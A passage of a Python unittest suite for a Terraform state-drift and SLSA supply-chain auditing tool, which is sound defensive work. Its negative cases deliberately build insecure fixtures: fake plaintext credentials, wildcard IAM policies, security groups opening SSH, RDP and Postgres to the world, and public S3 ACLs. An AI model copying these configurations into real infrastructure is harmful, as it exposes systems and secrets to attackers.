#!/usr/bin/env python3
"""Comprehensive Zero-Dependency Unittest Suite for Book161 Terraform State Drift & SLSA Suite.

Covers:
  - TFDRIFT-001..TFDRIFT-020 positive & negative cases (HCL, .tfstate, plan JSON, live snapshot)
  - SLSA-001..SLSA-020 positive & negative cases (DSSE, SLSA v1.0 L0-L3, Fulcio/Rekor, GHA YAML,
    Dockerfile, CycloneDX/SPDX SBOM, OpenVEX, CVE SLA boundary math, reproducible builds)
  - TFSLSA-X01..TFSLSA-X05 compound correlation chains (trigger + single-pillar non-trigger)
  - OASIS SARIF 2.1.0 schema compliance, Markdown/JSON reports, deterministic SHA-256 digests
  - CLI exit codes (0 pass, 1 input error, 2 policy failure) and malformed JSON resilience

Run with zero bytecode artifacts:
  PYTHONDONTWRITEBYTECODE=1 python3 -B -m unittest discover -s code_samples -v
"""

from __future__ import annotations

import base64
import datetime as _dt
import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from typing import Any

SUITE_DIR = Path(__file__).resolve().parent
if str(SUITE_DIR) not in sys.path:
    sys.path.insert(0, str(SUITE_DIR))

import iac_slsa_sarif_gate_cli as gate_cli
import slsa_supply_chain_auditor as slsa_mod
import terraform_state_drift_auditor as tf_mod

SAMPLE_SHA256_A = "a" * 64
SAMPLE_SHA256_B = "b" * 64
SAMPLE_SHA1_40 = "0123456789abcdef0123456789abcdef01234567"
REF_TIME = _dt.datetime(2026, 6, 15, 12, 0, 0, tzinfo=_dt.timezone.utc)


def _rule_ids(findings: list[Any]) -> set[str]:
    out: set[str] = set()
    for f in findings:
        out.add(f["rule_id"] if isinstance(f, dict) else f.rule_id)
    return out


def _hardened_tfstate() -> dict[str, Any]:
    return {
        "version": 4,
        "terraform_version": "1.9.8",
        "serial": 42,
        "lineage": "f3a81e12-8b4d-4d68-a892-123456789abc",
        "previous_state_metadata": {
            "lineage": "f3a81e12-8b4d-4d68-a892-123456789abc",
            "serial": 41,
        },
        "backend": {
            "type": "s3",
            "config": {
                "bucket": "corp-prod-tfstate",
                "encrypt": True,
                "kms_key_id": "arn:aws:kms:us-east-1:111122223333:key/abc-123",
                "dynamodb_table": "corp-prod-tflocks",
            },
        },
        "last_applied_timestamp": "2026-06-14T10:00:00Z",
        "drift_reconciliation_schedule": "cron(0 */6 * * ? *)",
        "outputs": {
            "vpc_id": {"value": "vpc-012345", "sensitive": False},
            "db_password": {"value": "REDACTED", "sensitive": True},
        },
        "resources": [
            {
                "type": "aws_kms_key",
                "name": "state_key",
                "instances": [{"attributes": {"id": "kms-1", "enable_key_rotation": True}}],
            },
            {
                "type": "aws_s3_bucket",
                "name": "state_bucket",
                "instances": [{"attributes": {"id": "corp-prod-tfstate", "acl": "private", "server_side_encryption_enabled": True}}],
            },
            {
                "type": "aws_s3_bucket_public_access_block",
                "name": "state_pab",
                "instances": [
                    {
                        "attributes": {
                            "id": "pab-1",
                            "block_public_acls": True,
                            "block_public_policy": True,
                            "ignore_public_acls": True,
                            "restrict_public_buckets": True,
                        }
                    }
                ],
            },
            {
                "type": "aws_s3_bucket_versioning",
                "name": "state_versioning",
                "instances": [
                    {
                        "attributes": {
                            "bucket": "corp-prod-tfstate",
                            "versioning_configuration": [{"status": "Enabled", "mfa_delete": "Enabled"}],
                        }
                    }
                ],
            },
            {
                "type": "aws_db_instance",
                "name": "orders",
                "instances": [{"attributes": {"id": "db-1", "storage_encrypted": True}}],
            },
            {
                "type": "aws_security_group",
                "name": "app_sg",
                "instances": [
                    {
                        "attributes": {
                            "id": "sg-1",
                            "ingress": [
                                {"from_port": 443, "to_port": 443, "protocol": "tcp", "cidr_blocks": ["10.20.0.0/16"]}
                            ],
                        }
                    }
                ],
            },
            {
                "type": "aws_iam_policy",
                "name": "scoped_read",
                "instances": [
                    {
                        "attributes": {
                            "id": "pol-1",
                            "policy": json.dumps(
                                {
                                    "Version": "2012-10-17",
                                    "Statement": [
                                        {
                                            "Effect": "Allow",
                                            "Action": ["s3:GetObject"],
                                            "Resource": ["arn:aws:s3:::corp-prod-artifacts/*"],
                                        }
                                    ],
                                }
                            ),
                        }
                    }
                ],
            },
            {
                "type": "aws_iam_role",
                "name": "ci_deploy",
                "instances": [
                    {
                        "attributes": {
                            "id": "role-1",
                            "assume_role_policy": json.dumps(
                                {
                                    "Version": "2012-10-17",
                                    "Statement": [
                                        {
                                            "Effect": "Allow",
                                            "Principal": {"AWS": "arn:aws:iam::222233334444:root"},
                                            "Action": "sts:AssumeRole",
                                            "Condition": {"StringEquals": {"sts:ExternalId": "ext-9988"}},
                                        }
                                    ],
                                }
                            ),
                        }
                    }
                ],
            },
        ],
        "live_snapshot": {
            "resources": {
                "aws_db_instance.orders": {"id": "db-1", "storage_encrypted": True},
                "aws_kms_key.state_key": {"id": "kms-1", "enable_key_rotation": True},
            }
        },
    }


def _hardened_hcl() -> str:
    return f'''
terraform {{
  required_version = ">= 1.9.0, < 2.0.0"
  backend "s3" {{
    bucket         = "corp-prod-tfstate"
    key            = "prod/terraform.tfstate"
    region         = "us-east-1"
    encrypt        = true
    kms_key_id     = "arn:aws:kms:us-east-1:111122223333:key/abc"
    dynamodb_table = "corp-prod-tflocks"
  }}
  required_providers {{
    aws = {{
      source  = "hashicorp/aws"
      version = "~> 5.60"
    }}
  }}
}}

module "vpc" {{
  source = "git::https://github.com/corp/tf-vpc.git?ref={SAMPLE_SHA1_40}"
}}

resource "aws_kms_key" "state" {{
  enable_key_rotation = true
  lifecycle {{
    prevent_destroy = true
  }}
}}

resource "aws_db_instance" "orders" {{
  storage_encrypted = true
  lifecycle {{
    prevent_destroy = true
  }}
}}

resource "aws_s3_bucket_versioning" "state_ver" {{
  bucket = "corp-prod-tfstate"
  versioning_configuration {{
    status     = "Enabled"
    mfa_delete = "Enabled"
  }}
}}

output "db_password" {{
  value     = var.db_password
  sensitive = true
}}
'''


def _hardened_slsa_bundle() -> dict[str, Any]:
    statement = {
        "_type": "https://in-toto.io/Statement/v1",
        "subject": [{"name": "ghcr.io/corp/payments-api", "digest": {"sha256": SAMPLE_SHA256_A}}],
        "predicateType": "https://slsa.dev/provenance/v1",
        "predicate": {
            "buildDefinition": {
                "buildType": "https://slsa-framework.github.io/github-actions-buildtypes/workflow/v1",
                "externalParameters": {
                    "workflow": {
                        "ref": "refs/heads/main",
                        "repository": "https://github.com/corp/payments-api",
                    }
                },
                "internalParameters": {
                    "hermetic": True,
                    "network_access": False,
                    "ephemeral_runner": True,
                },
                "resolvedDependencies": [
                    {
                        "uri": "git+https://github.com/corp/payments-api@refs/heads/main",
                        "digest": {"gitCommit": SAMPLE_SHA1_40, "sha256": SAMPLE_SHA256_B},
                    }
                ],
            },
            "runDetails": {
                "builder": {"id": "https://github.com/slsa-framework/slsa-github-generator/.github/workflows/generator_container_slsa3.yml@refs/tags/v2.0.0"},
                "metadata": {
                    "invocationId": "https://github.com/corp/payments-api/actions/runs/9001",
                    "startedOn": "2026-06-10T09:00:00Z",
                    "finishedOn": "2026-06-10T09:08:00Z",
                    "ephemeral": True,
                },
                "byproducts": [
                    {"name": "build.log", "digest": {"sha256": SAMPLE_SHA256_B}}
                ],
            },
        },
    }
    encoded_payload = base64.b64encode(json.dumps(statement).encode("utf-8")).decode("ascii")
    return {
        "dsseEnvelope": {
            "payloadType": "application/vnd.in-toto+json",
            "payload": encoded_payload,
            "signatures": [{"keyid": "fulcio-key-1", "sig": "MEUCIQDfakeValidBase64Sig=="}],
        },
        "verificationMaterial": {
            "certificate": {
                "oidc_issuer": "https://token.actions.githubusercontent.com",
                "san": "https://github.com/corp/payments-api/.github/workflows/release.yml@refs/heads/main",
            },
            "tlogEntries": [
                {
                    "logIndex": 98765432,
                    "integratedTime": "2026-06-10T09:08:15Z",
                    "inclusionProof": {"logIndex": 98765432, "rootHash": SAMPLE_SHA256_A},
                }
            ],
        },
        "deployment_manifest": {
            "artifact": "ghcr.io/corp/payments-api",
            "deployed_sha256": SAMPLE_SHA256_A,
        },
        "required_slsa_level": 3,
    }


def _hardened_sbom_cdx() -> dict[str, Any]:
    return {
        "bomFormat": "CycloneDX",
        "specVersion": "1.5",
        "metadata": {
            "timestamp": "2026-06-10T09:05:00Z",
            "tools": [{"vendor": "anchore", "name": "syft", "version": "1.12.0"}],
        },
        "components": [
            {
                "name": "openssl-lib",
                "version": "3.2.2",
                "purl": "pkg:generic/openssl@3.2.2",
                "hashes": [{"alg": "SHA-256", "content": SAMPLE_SHA256_A}],
                "licenses": [{"license": {"id": "Apache-2.0"}}],
            }
        ],
    }


def _hardened_sla_bundle() -> dict[str, Any]:
    return {
        "evaluation_time": "2026-06-15T12:00:00Z",
        "vulnerabilities": [
            {"id": "CVE-2026-0001", "severity": "HIGH", "detected_at": "2026-06-01T00:00:00Z"},
            {"id": "CVE-2026-0002", "severity": "CRITICAL", "detected_at": "2026-05-01T00:00:00Z"},
        ],
        "vex_statements": [
            {
                "cve_id": "CVE-2026-0002",
                "status": "not_affected",
                "justification": "vulnerable_code_not_in_execute_path",
                "expires_at": "2026-09-01T00:00:00Z",
            }
        ],
        "reproducible_builds": [
            {"source_commit": SAMPLE_SHA1_40, "artifact": "payments-api", "sha256": SAMPLE_SHA256_A},
            {"source_commit": SAMPLE_SHA1_40, "artifact": "payments-api", "sha256": SAMPLE_SHA256_A},
        ],
        "sla_governance": {
            "security_owner": "sec-platform@corp.example",
            "escalation_channel": "#sec-supply-chain-oncall",
            "attestation_retention_days": 730,
            "break_glass_audit_logging": True,
        },
    }


def _hardened_workflow_yaml() -> str:
    return f"""
name: Hardened Release
on:
  push:
    branches: [main]
permissions:
  contents: read
  id-token: write
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@{SAMPLE_SHA1_40}
      - name: Install locked deps
        run: npm ci
      - name: Scan image
        uses: docker://ghcr.io/corp/scanner@sha256:{SAMPLE_SHA256_A}
"""


class TestTerraformStateDriftRules(unittest.TestCase):
    """Pillar 1: Positive & negative tests covering TFDRIFT-001..TFDRIFT-020."""

    def test_hardened_tfstate_zero_findings(self) -> None:
        f = tf_mod.audit_tfstate_payload(_hardened_tfstate(), "prod.tfstate", reference_time=REF_TIME)
        self.assertEqual(f, [])

    def test_hardened_hcl_zero_findings(self) -> None:
        f = tf_mod.audit_hcl_source(_hardened_hcl(), "main.tf")
        self.assertEqual(f, [])

    def test_tfdrift_001_plaintext_aws_key_in_state(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {"type": "aws_iam_access_key", "name": "ci", "instances": [{"attributes": {"id": "AKIAIOSFODNN7EXAMPLE12"[:20]}}]}
        )
        self.assertIn("TFDRIFT-001", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_001_plaintext_db_password_in_state(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {"type": "aws_db_instance", "name": "p", "instances": [{"attributes": {"master_password": "SuperSecretProdPass99!", "storage_encrypted": True}}]}
        )
        self.assertIn("TFDRIFT-001", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_001_hardcoded_secret_in_hcl(self) -> None:
        hcl = 'variable "k" { default = "' + 'ghp_' + '1234567890abcdefghij123456" }\n'
        self.assertIn("TFDRIFT-001", _rule_ids(tf_mod.audit_hcl_source(hcl, "vars.tf")))

    def test_tfdrift_001_ignores_kms_arn_and_redacted_placeholder(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {"type": "aws_secretsmanager_secret", "name": "x", "instances": [{"attributes": {"secret_key": "arn:aws:kms:us-east-1:123:key/1", "password": "REDACTED"}}]}
        )
        self.assertNotIn("TFDRIFT-001", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_002_unencrypted_s3_backend_state(self) -> None:
        st = _hardened_tfstate()
        st["backend"]["config"]["encrypt"] = False
        self.assertIn("TFDRIFT-002", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_002_missing_kms_key_hcl(self) -> None:
        hcl = 'terraform { required_version = ">= 1.6.0" backend "s3" { bucket = "b" encrypt = true dynamodb_table = "t" } }\n'
        self.assertIn("TFDRIFT-002", _rule_ids(tf_mod.audit_hcl_source(hcl, "backend.tf")))

    def test_tfdrift_002_gcs_backend_unencrypted(self) -> None:
        st = _hardened_tfstate()
        st["backend"] = {"type": "gcs", "config": {"encrypt": False, "state_locking": True}}
        self.assertIn("TFDRIFT-002", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_003_missing_s3_locking_state(self) -> None:
        st = _hardened_tfstate()
        del st["backend"]["config"]["dynamodb_table"]
        self.assertIn("TFDRIFT-003", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_003_use_lockfile_satisfies_locking_hcl(self) -> None:
        hcl = '''terraform {
  required_version = ">= 1.10.0"
  backend "s3" {
    bucket       = "b"
    encrypt      = true
    kms_key_id   = "arn:aws:kms:us-east-1:111:key/1"
    use_lockfile = true
  }
}'''
        self.assertNotIn("TFDRIFT-003", _rule_ids(tf_mod.audit_hcl_source(hcl, "backend.tf")))

    def test_tfdrift_003_missing_locking_hcl(self) -> None:
        hcl = 'terraform { required_version = ">= 1.6.0" backend "s3" { bucket = "b" encrypt = true kms_key_id = "arn:aws:kms:us-east-1:1:key/1" } }'
        self.assertIn("TFDRIFT-003", _rule_ids(tf_mod.audit_hcl_source(hcl, "backend.tf")))

    def test_tfdrift_004_iam_wildcard_in_state(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {
                "type": "aws_iam_policy",
                "name": "admin",
                "instances": [{"attributes": {"policy": json.dumps({"Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]})}}],
            }
        )
        self.assertIn("TFDRIFT-004", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_004_iam_wildcard_in_hcl(self) -> None:
        hcl = '''resource "aws_iam_policy" "bad" {
  policy = <<EOF
  {"Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}
EOF
}'''
        self.assertIn("TFDRIFT-004", _rule_ids(tf_mod.audit_hcl_source(hcl, "iam.tf")))

    def test_tfdrift_004_deny_wildcard_not_flagged(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {
                "type": "aws_iam_policy",
                "name": "guard",
                "instances": [{"attributes": {"policy": json.dumps({"Statement": [{"Effect": "Deny", "Action": "*", "Resource": "*"}]})}}],
            }
        )
        self.assertNotIn("TFDRIFT-004", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_005_live_snapshot_out_of_band_drift(self) -> None:
        st = _hardened_tfstate()
        st["live_snapshot"]["resources"]["aws_db_instance.orders"]["storage_encrypted"] = False
        self.assertIn("TFDRIFT-005", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_005_plan_resource_drift(self) -> None:
        plan = {
            "format_version": "1.2",
            "terraform_version": "1.9.0",
            "resource_drift": [
                {"address": "aws_security_group.web", "type": "aws_security_group", "change": {"actions": ["update"], "after": {}}}
            ],
        }
        self.assertIn("TFDRIFT-005", _rule_ids(tf_mod.audit_tfplan_payload(plan, "plan.json")))

    def test_tfdrift_006_public_s3_acl_state(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append({"type": "aws_s3_bucket", "name": "pub", "instances": [{"attributes": {"acl": "public-read"}}]})
        self.assertIn("TFDRIFT-006", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_006_disabled_public_access_block_state(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {
                "type": "aws_s3_bucket_public_access_block",
                "name": "weak",
                "instances": [{"attributes": {"block_public_acls": True, "block_public_policy": False, "ignore_public_acls": True, "restrict_public_buckets": True}}],
            }
        )
        self.assertIn("TFDRIFT-006", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_006_public_acl_hcl(self) -> None:
        hcl = 'resource "aws_s3_bucket_acl" "b" { acl = "public-read-write" }'
        self.assertIn("TFDRIFT-006", _rule_ids(tf_mod.audit_hcl_source(hcl, "s3.tf")))

    def test_tfdrift_007_sg_ssh_world_open_state(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {
                "type": "aws_security_group",
                "name": "ssh_open",
                "instances": [{"attributes": {"ingress": [{"from_port": 22, "to_port": 22, "protocol": "tcp", "cidr_blocks": ["0.0.0.0/0"]}]}}],
            }
        )
        self.assertIn("TFDRIFT-007", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_007_sg_ipv6_postgres_open_rule(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {
                "type": "aws_security_group_rule",
                "name": "pg",
                "instances": [{"attributes": {"type": "ingress", "from_port": 5432, "to_port": 5432, "protocol": "tcp", "ipv6_cidr_blocks": ["::/0"]}}],
            }
        )
        self.assertIn("TFDRIFT-007", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_007_sg_https_443_not_flagged(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {
                "type": "aws_security_group",
                "name": "web443",
                "instances": [{"attributes": {"ingress": [{"from_port": 443, "to_port": 443, "protocol": "tcp", "cidr_blocks": ["0.0.0.0/0"]}]}}],
            }
        )
        self.assertNotIn("TFDRIFT-007", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_007_sg_world_open_hcl(self) -> None:
        hcl = 'resource "aws_security_group_rule" "rdp" { from_port = 3389 to_port = 3389 protocol = "tcp" cidr_blocks = ["0.0.0.0/0"] }'
        self.assertIn("TFDRIFT-007", _rule_ids(tf_mod.audit_hcl_source(hcl, "sg.tf")))

    def test_tfdrift_008_unpinned_git_module_hcl(self) -> None:
        hcl = 'module "net" { source = "git::https://github.com/org/net.git?ref=main" }'
        self.assertIn("TFDRIFT-008", _rule_ids(tf_mod.audit_hcl_source(hcl, "mod.tf")))

    def test_tfdrift_008_unpinned_registry_module_hcl(self) -> None:
        hcl = 'module "vpc" { source = "terraform-aws-modules/vpc/aws" }'
        self.assertIn("TFDRIFT-008", _rule_ids(tf_mod.audit_hcl_source(hcl, "mod.tf")))

    def test_tfdrift_008_unpinned_provider_hcl(self) -> None:
        hcl = '''terraform {
  required_version = ">= 1.8.0"
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}'''
        self.assertIn("TFDRIFT-008", _rule_ids(tf_mod.audit_hcl_source(hcl, "versions.tf")))

    def test_tfdrift_008_local_module_not_flagged(self) -> None:
        hcl = 'module "internal" { source = "./modules/internal" }'
        self.assertNotIn("TFDRIFT-008", _rule_ids(tf_mod.audit_hcl_source(hcl, "mod.tf")))

    def test_tfdrift_009_unmasked_sensitive_output_state(self) -> None:
        st = _hardened_tfstate()
        st["outputs"]["api_secret_token"] = {"value": "tok_live_999888", "sensitive": False}
        self.assertIn("TFDRIFT-009", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_009_unmasked_sensitive_output_hcl(self) -> None:
        hcl = 'output "master_password" { value = aws_db_instance.orders.password }'
        self.assertIn("TFDRIFT-009", _rule_ids(tf_mod.audit_hcl_source(hcl, "out.tf")))

    def test_tfdrift_009_plan_output_changes_sensitive(self) -> None:
        plan = {
            "format_version": "1.2",
            "terraform_version": "1.9.0",
            "output_changes": {"client_secret": {"after": "rawsecret99", "after_sensitive": False}},
        }
        self.assertIn("TFDRIFT-009", _rule_ids(tf_mod.audit_tfplan_payload(plan, "p.json")))

    def test_tfdrift_010_kms_rotation_disabled_state(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append({"type": "aws_kms_key", "name": "norot", "instances": [{"attributes": {"enable_key_rotation": False}}]})
        self.assertIn("TFDRIFT-010", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_010_kms_rotation_missing_hcl(self) -> None:
        hcl = 'resource "aws_kms_key" "k" { description = "no rotation" lifecycle { prevent_destroy = true } }'
        self.assertIn("TFDRIFT-010", _rule_ids(tf_mod.audit_hcl_source(hcl, "kms.tf")))

    def test_tfdrift_011_lineage_mismatch(self) -> None:
        st = _hardened_tfstate()
        st["previous_state_metadata"]["lineage"] = "00000000-0000-0000-0000-000000000000"
        self.assertIn("TFDRIFT-011", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_011_serial_regression(self) -> None:
        st = _hardened_tfstate()
        st["previous_state_metadata"]["serial"] = 99
        self.assertIn("TFDRIFT-011", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_011_legacy_state_version_3(self) -> None:
        st = _hardened_tfstate()
        st["version"] = 3
        self.assertIn("TFDRIFT-011", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_012_destructive_plan_replace_rds(self) -> None:
        plan = {
            "format_version": "1.2",
            "terraform_version": "1.9.0",
            "resource_changes": [
                {"address": "aws_db_instance.orders", "type": "aws_db_instance", "change": {"actions": ["delete", "create"], "after": {"storage_encrypted": True}}}
            ],
        }
        self.assertIn("TFDRIFT-012", _rule_ids(tf_mod.audit_tfplan_payload(plan, "plan.json")))

    def test_tfdrift_012_update_only_plan_not_flagged(self) -> None:
        plan = {
            "format_version": "1.2",
            "terraform_version": "1.9.0",
            "resource_changes": [
                {"address": "aws_db_instance.orders", "type": "aws_db_instance", "change": {"actions": ["update"], "after": {"storage_encrypted": True}}}
            ],
        }
        self.assertNotIn("TFDRIFT-012", _rule_ids(tf_mod.audit_tfplan_payload(plan, "plan.json")))

    def test_tfdrift_013_local_backend_hcl(self) -> None:
        hcl = 'terraform { required_version = ">= 1.8.0" backend "local" { path = "terraform.tfstate" } }'
        self.assertIn("TFDRIFT-013", _rule_ids(tf_mod.audit_hcl_source(hcl, "backend.tf")))

    def test_tfdrift_013_workspace_tfstate_flag(self) -> None:
        f = tf_mod.audit_tfstate_payload(_hardened_tfstate(), "terraform.tfstate", reference_time=REF_TIME, check_workspace_commit=True)
        self.assertIn("TFDRIFT-013", _rule_ids(f))

    def test_tfdrift_014_state_bucket_versioning_suspended_state(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {"type": "aws_s3_bucket_versioning", "name": "state_v", "instances": [{"attributes": {"bucket": "my-tfstate", "versioning_configuration": [{"status": "Suspended", "mfa_delete": "Disabled"}]}}]}
        )
        self.assertIn("TFDRIFT-014", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_014_state_bucket_mfa_delete_missing_hcl(self) -> None:
        hcl = '''resource "aws_s3_bucket_versioning" "tfstate_ver" {
  bucket = "prod-tfstate"
  versioning_configuration { status = "Enabled" }
}'''
        self.assertIn("TFDRIFT-014", _rule_ids(tf_mod.audit_hcl_source(hcl, "state.tf")))

    def test_tfdrift_015_orphaned_shadow_resource_in_live_snapshot(self) -> None:
        st = _hardened_tfstate()
        st["live_snapshot"]["resources"]["aws_instance.shadow_miner"] = {"id": "i-shadow999"}
        self.assertIn("TFDRIFT-015", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_016_unencrypted_rds_and_ebs_state(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append({"type": "aws_ebs_volume", "name": "data", "instances": [{"attributes": {"encrypted": False}}]})
        self.assertIn("TFDRIFT-016", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_016_unencrypted_db_hcl(self) -> None:
        hcl = 'resource "aws_db_instance" "legacy" { storage_encrypted = false lifecycle { prevent_destroy = true } }'
        self.assertIn("TFDRIFT-016", _rule_ids(tf_mod.audit_hcl_source(hcl, "db.tf")))

    def test_tfdrift_017_outdated_terraform_version_state(self) -> None:
        st = _hardened_tfstate()
        st["terraform_version"] = "1.2.9"
        self.assertIn("TFDRIFT-017", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_017_missing_required_version_hcl(self) -> None:
        hcl = 'terraform { required_providers { aws = { source = "hashicorp/aws" version = "~> 5.0" } } }'
        self.assertIn("TFDRIFT-017", _rule_ids(tf_mod.audit_hcl_source(hcl, "v.tf")))

    def test_tfdrift_018_wildcard_trust_policy_state(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {
                "type": "aws_iam_role",
                "name": "open_role",
                "instances": [{"attributes": {"assume_role_policy": json.dumps({"Statement": [{"Effect": "Allow", "Principal": "*", "Action": "sts:AssumeRole"}]})}}],
            }
        )
        self.assertIn("TFDRIFT-018", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_018_cross_account_root_without_external_id_hcl(self) -> None:
        hcl = '''resource "aws_iam_role" "partner" {
  assume_role_policy = "{\"Statement\":[{\"Effect\":\"Allow\",\"Principal\":{\"AWS\":\"arn:aws:iam::999988887777:root\"}}]}"
}'''
        self.assertIn("TFDRIFT-018", _rule_ids(tf_mod.audit_hcl_source(hcl, "role.tf")))

    def test_tfdrift_019_missing_prevent_destroy_hcl(self) -> None:
        hcl = 'resource "aws_db_instance" "orders" { storage_encrypted = true }'
        self.assertIn("TFDRIFT-019", _rule_ids(tf_mod.audit_hcl_source(hcl, "db.tf")))

    def test_tfdrift_020_stale_state_exceeds_168h_sla(self) -> None:
        st = _hardened_tfstate()
        st["last_applied_timestamp"] = "2026-06-01T00:00:00Z"
        self.assertIn("TFDRIFT-020", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_020_missing_drift_schedule_when_required(self) -> None:
        st = _hardened_tfstate()
        st["drift_reconciliation_schedule"] = "manual"
        st["require_drift_schedule"] = True
        self.assertIn("TFDRIFT-020", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))


class TestSLSASupplyChainRules(unittest.TestCase):
    """Pillar 2: Positive & negative tests covering SLSA-001..SLSA-020."""

    def test_hardened_slsa_l3_bundle_zero_findings(self) -> None:
        f, lvl = slsa_mod.audit_slsa_provenance(_hardened_slsa_bundle(), "att.json", reference_time=REF_TIME, min_slsa_level=3)
        self.assertEqual(f, [])
        self.assertEqual(lvl, 3)

    def test_hardened_sbom_zero_findings(self) -> None:
        self.assertEqual(slsa_mod.audit_sbom_payload(_hardened_sbom_cdx(), "sbom.cdx.json"), [])

    def test_hardened_sla_and_vex_zero_findings(self) -> None:
        self.assertEqual(slsa_mod.audit_vex_and_cve_sla(_hardened_sla_bundle(), "sla.json", reference_time=REF_TIME), [])

    def test_hardened_workflow_yaml_zero_findings(self) -> None:
        self.assertEqual(slsa_mod.audit_github_workflow_yaml(_hardened_workflow_yaml(), "release.yml"), [])

    def test_hardened_dockerfile_zero_findings(self) -> None:
        df = f"FROM gcr.io/distroless/python3@sha256:{SAMPLE_SHA256_A}\nCOPY app.py /app/\n"
        self.assertEqual(slsa_mod.audit_dockerfile(df, "Dockerfile"), [])

    def test_slsa_001_invalid_dsse_payload_type(self) -> None:
        b = _hardened_slsa_bundle()
        b["dsseEnvelope"]["payloadType"] = "text/plain"
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-001", _rule_ids(f))

    def test_slsa_001_empty_dsse_signatures(self) -> None:
        b = _hardened_slsa_bundle()
        b["dsseEnvelope"]["signatures"] = []
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-001", _rule_ids(f))

    def test_slsa_001_corrupt_base64_payload(self) -> None:
        b = _hardened_slsa_bundle()
        b["dsseEnvelope"]["payload"] = "!!!not-base64!!!"
        f, lvl = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-001", _rule_ids(f))
        self.assertEqual(lvl, 0)

    def test_slsa_001_raw_unsigned_intoto_statement(self) -> None:
        stmt = json.loads(base64.b64decode(_hardened_slsa_bundle()["dsseEnvelope"]["payload"]).decode("utf-8"))
        f, lvl = slsa_mod.audit_slsa_provenance(stmt, "raw.json", reference_time=REF_TIME)
        self.assertIn("SLSA-001", _rule_ids(f))
        self.assertEqual(lvl, 1)

    def test_slsa_001_invalid_subject_sha256_length(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["subject"][0]["digest"]["sha256"] = "deadbeef"
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-001", _rule_ids(f))

    def test_slsa_002_legacy_slsa_v02_predicate_rejected(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicateType"] = "https://slsa.dev/provenance/v0.2"
